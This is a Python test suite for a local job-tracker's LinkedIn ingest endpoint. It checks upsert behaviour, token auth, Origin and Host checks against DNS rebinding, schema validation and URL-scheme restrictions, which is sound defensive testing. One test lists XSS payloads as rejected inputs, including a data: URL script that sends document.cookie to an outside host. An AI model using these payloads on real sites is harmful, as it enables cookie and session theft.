"""Self-check for /api/ingest/linkedin: card insert, detail enrich, no clobber,
the delivery contract the extension's retry loop depends on, and the checks
that keep any other page in your browser out of the endpoint."""
import io
import os
import sqlite3
from unittest.mock import patch

from test_support import DB, assert_test_db

assert_test_db()
# Pinned here so the suite never creates or reads the real token file.
TOKEN = "test-token-not-a-secret"
os.environ["JOB_BOT_INGEST_TOKEN"] = TOKEN

from app import create_app  # noqa: E402  — must follow the env vars

URL = "https://www.linkedin.com/jobs/view/4321/"
# What the extension sends on every ingest POST.
H = {"X-JobBot-Token": TOKEN}


def _count(url):
    conn = sqlite3.connect(DB)
    try:
        return conn.execute("SELECT COUNT(*) FROM jobs WHERE url=?", (url,)).fetchone()[0]
    finally:
        conn.close()


def test_ingest():
    with patch("app.load_config", return_value={}), patch("app._start_scheduler"):
        client = create_app().test_client()

    # A card: title/company/location only, easy_apply unknown.
    r = client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
        {"url": URL, "title": "Mech Eng Co-op", "company": "AMD", "location": "Markham, ON"},
        {"url": "https://example.com/not-linkedin", "title": "nope"},
    ]})
    assert r.json["saved"] == 1 and r.json["skipped"] == 1, r.json

    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row
    row = conn.execute("SELECT * FROM jobs WHERE url=?", (URL,)).fetchone()
    assert row["company"] == "AMD" and row["source"] == "linkedin"
    assert row["description"] is None and row["easy_apply"] is None

    # You applied and it got queued, then the same card scrolls past again.
    # updated_at is queue order (app.py) and the timeline's applied date, so
    # passive re-capture must leave both the status and the clock alone.
    conn.execute(
        "UPDATE jobs SET status='applied', updated_at='2026-01-01 00:00:00' WHERE url=?",
        (URL,),
    )
    conn.commit()

    # Opening the job enriches the same row instead of duplicating it.
    r = client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
        {"url": URL, "title": "Mech Eng Co-op", "description": "Design stuff.",
         "applicant_count": 31, "easy_apply": False,
         "apply_url": "https://careers.amd.com/x"},
    ]})
    assert r.json["saved"] == 1, r.json

    rows = conn.execute("SELECT * FROM jobs WHERE url=?", (URL,)).fetchall()
    assert len(rows) == 1, "upsert duplicated the job"
    row = rows[0]
    assert row["description"] == "Design stuff."
    assert row["applicant_count"] == 31
    assert row["easy_apply"] == 0
    assert row["apply_url"] == "https://careers.amd.com/x"
    assert row["company"] == "AMD", "card-only field was wiped by the detail payload"
    assert row["status"] == "applied", "re-ingest reset the status"
    assert row["updated_at"] == "2026-01-01 00:00:00", "re-ingest bumped updated_at"
    assert row["discovered_at"] is not None
    conn.close()
    print("  ok  card insert, detail enrich, nothing clobbered")


def test_redelivery_is_a_no_op():
    """At-least-once delivery means the same payload can arrive twice."""
    with patch("app.load_config", return_value={}), patch("app._start_scheduler"):
        client = create_app().test_client()
    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row

    before = dict(conn.execute("SELECT * FROM jobs WHERE url=?", (URL,)).fetchone())
    payload = {"url": URL, "title": "Mech Eng Co-op", "description": "Design stuff.",
               "applicant_count": 31, "easy_apply": False,
               "apply_url": "https://careers.amd.com/x"}

    for _ in range(3):
        r = client.post("/api/ingest/linkedin", headers=H, json={"jobs": [payload]})
        assert r.status_code == 200, r.json

    rows = conn.execute("SELECT * FROM jobs WHERE url=?", (URL,)).fetchall()
    assert len(rows) == 1, "redelivery created a second row"
    assert dict(rows[0]) == before, "redelivery changed the row"
    conn.close()
    print("  ok  duplicate delivery leaves exactly one unchanged row")


def test_batch_limit():
    """A 200 must mean the whole batch landed, so oversize is rejected, not trimmed."""
    with patch("app.load_config", return_value={}), patch("app._start_scheduler"):
        client = create_app().test_client()
    conn = sqlite3.connect(DB)
    job = lambda i: {"url": f"https://www.linkedin.com/jobs/view/{i}/", "title": f"Job {i}"}

    count_before = conn.execute("SELECT COUNT(*) FROM jobs").fetchone()[0]
    r = client.post("/api/ingest/linkedin", headers=H, json={"jobs": [job(i) for i in range(9000, 9201)]})
    assert r.status_code == 413, r.json
    assert conn.execute("SELECT COUNT(*) FROM jobs").fetchone()[0] == count_before, (
        "a rejected batch must not write anything")

    # Exactly at the limit: accepted, and every item accounted for.
    r = client.post("/api/ingest/linkedin", headers=H, json={"jobs": [job(i) for i in range(1000, 1200)]})
    assert r.status_code == 200, r.json
    assert r.json["received"] == 200
    assert r.json["saved"] + r.json["skipped"] == r.json["received"], r.json
    assert conn.execute("SELECT COUNT(*) FROM jobs").fetchone()[0] == count_before + 200
    conn.close()
    print("  ok  201 jobs rejected whole, 200 accepted whole")


def test_company_is_not_a_location():
    """
    LinkedIn renders company and location in one metadata strip, so a client
    that picks the wrong segment sends the company as the location. COALESCE
    only stops NULLs, so without this guard "AMD" would overwrite "Markham, ON".
    """
    with patch("app.load_config", return_value={}), patch("app._start_scheduler"):
        client = create_app().test_client()
    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row
    url = "https://www.linkedin.com/jobs/view/5150/"

    client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
        {"url": url, "title": "Mech Co-op", "company": "AMD", "location": "Markham, ON"},
    ]})
    location = lambda: conn.execute("SELECT location FROM jobs WHERE url=?", (url,)).fetchone()[0]
    assert location() == "Markham, ON"

    # The detail pass mistakes the company for the location.
    r = client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
        {"url": url, "company": "AMD", "location": "AMD", "description": "Design stuff."},
    ]})
    assert r.status_code == 200, r.json
    assert location() == "Markham, ON", "the company name overwrote a good location"

    # Same, but the company text carries a tagline, so a raw == comparison misses.
    client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
        {"url": url, "company": "AMD · 10,001+ employees", "location": "AMD",
         "description": "Design stuff."},
    ]})
    assert location() == "Markham, ON", "normalisation failed to spot the company"

    client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
        {"url": url, "company": "AMD\nFollow", "location": " amd ", "description": "Design stuff."},
    ]})
    assert location() == "Markham, ON", "casing/whitespace slipped past the guard"

    # A real location still lands, and a company that merely shares a word does
    # not trip the guard.
    client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
        {"url": url, "company": "AMD", "location": "Richmond Hill, ON (Hybrid)"},
    ]})
    assert location() == "Richmond Hill, ON (Hybrid)", "a good location was rejected"
    conn.close()
    print("  ok  a company name never overwrites a known location")


def test_auth_is_required():
    """
    Binding to loopback does not keep the browser out: every page you visit
    can POST to 127.0.0.1 from your own machine, and CORS stops it reading the
    reply, never sending the request.
    """
    with patch("app.load_config", return_value={}), patch("app._start_scheduler"):
        client = create_app().test_client()
    job = {"url": "https://www.linkedin.com/jobs/view/7001/", "title": "Drive-by"}
    stored = lambda: _count("https://www.linkedin.com/jobs/view/7001/")

    r = client.post("/api/ingest/linkedin", json={"jobs": [job]})
    assert r.status_code == 401, "an unauthenticated POST was accepted"

    r = client.post("/api/ingest/linkedin", headers={"X-JobBot-Token": "guess"},
                    json={"jobs": [job]})
    assert r.status_code == 401, "a wrong token was accepted"
    assert stored() == 0, "a rejected request still wrote to the database"

    # A page on the web, reaching in with the token somehow: still refused,
    # because its Origin says what it is.
    r = client.post("/api/ingest/linkedin",
                    headers={**H, "Origin": "https://evil.example"}, json={"jobs": [job]})
    assert r.status_code == 403, "a web-page Origin was accepted"

    # DNS rebinding: a hostile name that resolves to 127.0.0.1 still arrives
    # with its own Host header.
    r = client.post("/api/ingest/linkedin", headers={**H, "Host": "evil.example"},
                    json={"jobs": [job]})
    assert r.status_code == 403, "a non-loopback Host was accepted"

    # Not JSON: a cross-site fetch that avoids the preflight cannot set this
    # content type, so requiring it closes the simple-request route in.
    r = client.post("/api/ingest/linkedin", headers=H, data="jobs=1",
                    content_type="application/x-www-form-urlencoded")
    assert r.status_code == 415, "a non-JSON body was accepted"
    assert stored() == 0, "a rejected request still wrote to the database"

    # The extension's own request, with its extension Origin, goes through.
    r = client.post("/api/ingest/linkedin",
                    headers={**H, "Origin": "chrome-extension://abcdefghijklmnop"},
                    json={"jobs": [job]})
    assert r.status_code == 200, r.json
    assert stored() == 1
    print("  ok  ingest needs the token, a loopback Host and a non-web Origin")


def test_token_route_is_extension_only():
    """
    The extension bootstraps its token over this route. A web page can send
    the same GET — it just cannot read the answer, because no CORS header is
    ever returned. That asymmetry is the whole point, so assert it.
    """
    with patch("app.load_config", return_value={}), patch("app._start_scheduler"):
        client = create_app().test_client()
    r = client.get("/api/ingest/token")
    assert r.status_code == 200 and r.json["token"] == TOKEN
    assert not any(h.lower().startswith("access-control-") for h in r.headers.keys()), \
        "a CORS header would let any page read the token"

    assert client.get("/api/ingest/token",
                      headers={"Origin": "https://evil.example"}).status_code == 403
    assert client.get("/api/ingest/token", headers={"Host": "evil.example"}).status_code == 403
    print("  ok  the token route answers the extension and refuses web origins")


def test_schema_is_enforced():
    """Wrong types skip the job rather than being coerced into the database."""
    with patch("app.load_config", return_value={}), patch("app._start_scheduler"):
        client = create_app().test_client()
    url = "https://www.linkedin.com/jobs/view/7100/"
    base = {"url": url, "title": "Mech Co-op"}

    bad = [
        {**base, "title": {"$ne": None}},              # a dict is not a title
        {**base, "company": ["AMD"]},
        {**base, "description": 12345},
        {**base, "applicant_count": "31"},             # strings are not counts
        {**base, "applicant_count": -1},
        {**base, "applicant_count": 10 ** 9},
        {**base, "applicant_count": True},             # bool is an int in Python
        {**base, "easy_apply": "yes"},
        {**base, "url": "https://www.linkedin.com/feed/"},
        {**base, "url": "https://evil.example/jobs/view/1/"},
        {**base, "url": None},
        "not a dict",
        None,
        42,
    ]
    r = client.post("/api/ingest/linkedin", headers=H, json={"jobs": bad})
    assert r.status_code == 200, r.json
    assert r.json["saved"] == 0 and r.json["skipped"] == len(bad), r.json
    assert _count(url) == 0, "a malformed job reached the database"

    # The payload envelope itself.
    assert client.post("/api/ingest/linkedin", headers=H,
                       json={"jobs": "everything"}).status_code == 400
    assert client.post("/api/ingest/linkedin", headers=H, json=[{"url": url}]).status_code == 400
    assert client.post("/api/ingest/linkedin", headers=H, json={}).status_code == 400

    # And a well-formed job still lands, so the schema is not just refusing.
    r = client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
        {**base, "applicant_count": 31, "easy_apply": True, "company": "AMD"},
    ]})
    assert r.json["saved"] == 1, r.json
    print("  ok  wrong types and bad URLs are skipped, not coerced")


def test_apply_url_scheme_is_restricted():
    """
    apply_url is rendered into an href on the job detail page, so a
    javascript: or data: scheme stored here executes in JobBot's own origin
    the moment you click the button.
    """
    with patch("app.load_config", return_value={}), patch("app._start_scheduler"):
        client = create_app().test_client()
    url = "https://www.linkedin.com/jobs/view/7200/"
    for scheme in ["javascript:alert(document.cookie)",
                   "data:text/html,<script>fetch('http://x/'+document.cookie)</script>",
                   "vbscript:msgbox(1)", "file:///C:/Windows/System32/", "  javascript:alert(1)"]:
        r = client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
            {"url": url, "title": "Mech Co-op", "apply_url": scheme},
        ]})
        assert r.json["skipped"] == 1, f"{scheme!r} was accepted"

    conn = sqlite3.connect(DB)
    assert conn.execute("SELECT COUNT(*) FROM jobs WHERE url=?", (url,)).fetchone()[0] == 0
    r = client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
        {"url": url, "title": "Mech Co-op", "apply_url": "https://careers.amd.com/x"},
    ]})
    assert r.json["saved"] == 1, "a normal https apply link was rejected"
    conn.close()
    print("  ok  only http(s) apply links are stored")


def test_lengths_are_capped():
    with patch("app.load_config", return_value={}), patch("app._start_scheduler"):
        client = create_app().test_client()
    url = "https://www.linkedin.com/jobs/view/7300/"
    client.post("/api/ingest/linkedin", headers=H, json={"jobs": [{
        "url": url,
        "title": "T" * 5000,
        "company": "C" * 5000,
        "location": "L" * 5000,
        "description": "D" * 50000,
        "apply_url": "https://x.example/" + "p" * 5000,
    }]})
    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row
    row = conn.execute("SELECT * FROM jobs WHERE url=?", (url,)).fetchone()
    assert len(row["title"]) == 300 and len(row["company"]) == 200
    assert len(row["location"]) == 200 and len(row["description"]) == 20000
    assert len(row["apply_url"]) == 1000
    conn.close()
    print("  ok  every text field is capped at its documented length")


def test_capture_can_never_start_an_auto_apply():
    """
    The Playwright auto-apply path in app.py picks jobs with status='queued'.
    Passive capture writes 'discovered' and never touches status on conflict,
    so nothing the extension sends — however crafted — can enqueue a browser
    session against LinkedIn.
    """
    with patch("app.load_config", return_value={}), patch("app._start_scheduler"):
        client = create_app().test_client()
    url = "https://www.linkedin.com/jobs/view/7400/"
    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row

    client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
        {"url": url, "title": "Mech Co-op", "status": "queued", "source": "manual"},
    ]})
    row = conn.execute("SELECT * FROM jobs WHERE url=?", (url,)).fetchone()
    assert row["status"] == "discovered", "ingest honoured a client-supplied status"
    assert row["source"] == "linkedin", "ingest honoured a client-supplied source"

    # A job you queued yourself stays queued — capture enriches it, it does
    # not re-enqueue or de-queue it.
    conn.execute("UPDATE jobs SET status='queued' WHERE url=?", (url,))
    conn.commit()
    client.post("/api/ingest/linkedin", headers=H, json={"jobs": [
        {"url": url, "description": "Design cooling systems.", "status": "discovered"},
    ]})
    row = conn.execute("SELECT * FROM jobs WHERE url=?", (url,)).fetchone()
    assert row["status"] == "queued", "re-capture moved a job out of the apply queue"
    assert row["description"] == "Design cooling systems."

    # And the daily apply budget is untouched by capture.
    assert conn.execute("SELECT COUNT(*) FROM daily_stats").fetchone()[0] == 0, \
        "capture consumed part of the daily apply cap"

    # The ingest route reaches no automation code at all.
    src = io.open(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                               "web", "web_routes.py"), encoding="utf-8").read()
    body = src[src.index("def ingest_linkedin"):src.index("# \u2500\u2500 Demo seed")]
    # Comments stripped: the route explains in prose that it cannot reach the
    # Playwright path, and prose is not what calls it.
    body = "\n".join(l for l in body.splitlines() if not l.strip().startswith("#"))
    for name in ["_automate_worker", "jobs_linkedin", "playwright", "Playwright",
                 "sync_playwright", "threading", "subprocess"]:
        assert name not in body, f"the ingest route references {name}"
    conn.close()
    print("  ok  captured jobs land as 'discovered' and can never start Playwright")

if __name__ == "__main__":
    test_ingest()
    test_redelivery_is_a_no_op()
    test_batch_limit()
    test_company_is_not_a_location()
    test_auth_is_required()
    test_token_route_is_extension_only()
    test_schema_is_enforced()
    test_apply_url_scheme_is_restricted()
    test_lengths_are_capped()
    test_capture_can_never_start_an_auto_apply()
    print("ingest ok")
